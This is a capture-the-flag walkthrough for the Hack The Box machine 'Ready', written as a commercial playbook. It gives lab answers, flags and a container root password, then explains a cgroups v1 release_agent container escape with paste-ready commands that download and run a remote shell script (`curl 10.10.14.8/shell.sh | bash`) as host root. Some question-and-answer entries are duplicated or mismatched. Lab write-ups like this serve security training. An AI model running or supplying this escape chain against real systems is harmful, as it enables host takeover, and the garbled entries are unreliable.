# ⚡ SecLabs Playbook: Ready

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Linux-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Medium-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Ready** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Ready` |
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Tier** | Medium |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

> **Assessment Query / Target Milestone:** How many open TCP ports are listening on Ready?

* **Observed Evidence / Output:** 2

![step_01.png](./images/step_01.png)

> **Assessment Query / Target Milestone:** What version of Gitlab is running on 5080?

* **Observed Evidence / Output:** 11.4.7

![step_02.png](./images/step_02.png)

> **Assessment Query / Target Milestone:** What is the 2018 CVE ID for a server-side request forgery (SSRF) vulnerability in the project import function for this version of Gitlab?

* **Observed Evidence / Output:** CVE-2018-19571

![step_03.png](./images/step_03.png)

> **Assessment Query / Target Milestone:** Is Redis listening on the default Redis port on localhost on Ready?

* **Observed Evidence / Output:** yes

![step_04.png](./images/step_04.png)

> **Assessment Query / Target Milestone:** What is the 2018 CVE ID for a CRLF injection vulnerability in this version of GitLab?

* **Observed Evidence / Output:** CVE-2018-19585

![step_05.png](./images/step_05.png)

**Of the URL schemes available to the SSRF, which sends the fewest header lines making it the best candidate to use with this SSRF?**

* **Observed Evidence / Output:** git://

> **Assessment Query / Target Milestone:** What user is the webserver running as on Ready?

* **Observed Evidence / Output:** yes

![step_06.png](./images/step_06.png)

> **Assessment Query / Target Milestone:** What user is the webserver running as on Ready?

* **Observed Evidence / Output:** git

![step_07.png](./images/step_07.png)

![step_08.png](./images/step_08.png)

![step_09.png](./images/step_09.png)

> **Assessment Query / Target Milestone:** Submit the flag located in the dude user's home directory.
 
* **Observed Evidence / Output:** ef26074d475a1548b35aec91142ec98b

![step_10.png](./images/step_10.png)

> **Assessment Query / Target Milestone:** What is the root password in the gitlab container?

* **Observed Evidence / Output:** wW59U!ZKMbG9+*#h

```jsx
cat gitlab.rb | grep -v "^#" | grep .
```

![step_11.png](./images/step_11.png)

> **Assessment Query / Target Milestone:** What value is set in a very insecure manner for the web container in the backup docker-compose.yml file?

* **Observed Evidence / Output:** privileged

![step_12.png](./images/step_12.png)

> **Assessment Query / Target Milestone:** What is the name of the device that contains the host filesystem?

* **Observed Evidence / Output:** sda2

![step_13.png](./images/step_13.png)

**Submit the flag located in the root user's home directory.**

* **Observed Evidence / Output:** 064f1e0989653662ddc8c8adc07d8ea3

![step_14.png](./images/step_14.png)

![step_15.png](./images/step_15.png)

otra opción 

![step_16.png](./images/step_16.png)

> 
> 
> 
> # Idea en una frase
> 
> En cgroups **v1**, si puedes escribir en un controlador (p. ej. `cpu`, `memory`, etc.) y **configurar** `notify_on_release=1` y `release_agent=<ruta>`, el **kernel** ejecuta ese `release_agent` **en el host** cuando el cgroup se queda vacío. Si además apuntas el `release_agent` a un fichero del **filesystem del host** (vía la capa `upperdir` del overlay), consigues ejecutar comandos en el host desde el contenedor.
> 
> > Requisitos típicos
> > 
> > - Contenedor **privilegiado** (o al menos con `CAP_SYS_ADMIN`) y `/sys/fs/cgroup` montado **RW**.
> > - **cgroups v1** (en v2 esto está restringido).
> > - El rootfs del contenedor es **overlayfs** con `upperdir` visible en `/etc/mtab` o `/proc/self/mountinfo`.
> 
> ---
> 
> # Las líneas, explicadas
> 
> ```bash
> d=`dirname $(ls -x /s*/fs/c*/*/r* | head -n1)`
> 
> ```
> 
> - Busca un controlador de cgroup con el archivo `release_agent`.
>     
>     Ej.: te devolverá algo como `/sys/fs/cgroup/<controlador>`.
>     
>     `d` quedará en **ese directorio del cgroup**.
>     
> 
> ```bash
> mkdir -p $d/w; echo 1 > $d/w/notify_on_release
> 
> ```
> 
> - Crea un **sub-cgroup** `w`.
> - Activa `notify_on_release` (=1) para que, cuando `w` se quede **vacío** de procesos, el kernel dispare el `release_agent`.
> 
> ```bash
> t=`sed -n 's/.*upperdir=\([^,]*\).*/\1/p' /etc/mtab`
> 
> ```
> 
> - **OJO**: en tu texto aparece `\perdir`, pero lo correcto es **`upperdir`**.
> - Extrae la ruta del **`upperdir` del overlayfs** desde `/etc/mtab`.
>     - `t` quedará en una ruta **del host** (p. ej. `/var/lib/docker/overlay2/<id>/diff`), que corresponde a `/` **dentro del contenedor**.
> 
> ```bash
> echo $t/c > $d/release_agent
> printf '#!/bin/sh\ncurl 10.10.14.8/shell.sh | bash' > /c
> chmod +x /c
> 
> ```
> 
> - Indicas al kernel que el `release_agent` es **`$t/c`** (archivo en el host).
> - Creas en el contenedor `/c` (que **mapea a `$t/c` en el host** gracias al overlay).
> - Ese `/c` contiene tu comando (descargar y ejecutar `shell.sh`). Lo haces ejecutable.
> 
> ```bash
> sh -c "echo 0 > $d/w/cgroup.procs"
> 
> ```
> 
> - Mueves **ese `sh` efímero** al cgroup `w` escribiendo **`0`** (que significa “mi propio PID”).
> - El `sh` termina tras hacer el `echo`, **`w` se queda vacío** y el kernel **dispara `release_agent`** → ejecuta **`$t/c` en el host** como root del host.
> 
> ---
> 
> # Versión “limpia” que puedes pegar (con `upperdir` correcto)
> 
> ```bash
> # 1) Localiza un controlador con release_agent
> d="$(dirname "$(ls -x /sys/fs/cgroup/*/release_agent 2>/dev/null | head -n1)")"
> 
> # 2) Crea subcgroup y activa notificación al vaciarse
> mkdir -p "$d/w"
> echo 1 > "$d/w/notify_on_release"
> 
> # 3) Obtén la ruta del upperdir del overlay (host)
> t="$(sed -n 's/.*upperdir=\([^,]*\).*/\1/p' /etc/mtab)"
> 
> # 4) Apunta release_agent al archivo del host ($t/c) y prepara el script
> echo "$t/c" > "$d/release_agent"
> printf '#!/bin/sh\ncurl -s 10.10.14.8/shell.sh | bash\n' > /c
> chmod +x /c
> 
> # 5) Dispara el release: coloca un proceso efímero en el cgroup y que termine
> sh -c "echo 0 > '$d/w/cgroup.procs'"
> 
> ```
> 
> > Demostración inocua (por si quieres probar sin shell):
> > 
> > 
> > Cambia el contenido de `/c` por:
> > 
> > `printf '#!/bin/sh\nid > /tmp/proof_from_host\n' > /c`
> > 
> > Luego mira **en el host** `/tmp/proof_from_host`.
> >

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Audit listening sockets via `ss -tulpn`, apply UFW / iptables rules, and patch daemon binaries. | `nmap -p- --open -T4 $TARGET_IP` |
| **Local Privilege Escalation** | Apply OS kernel security updates and implement centralized secret management. | `uname -r && apt-get -s upgrade | grep -i security` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
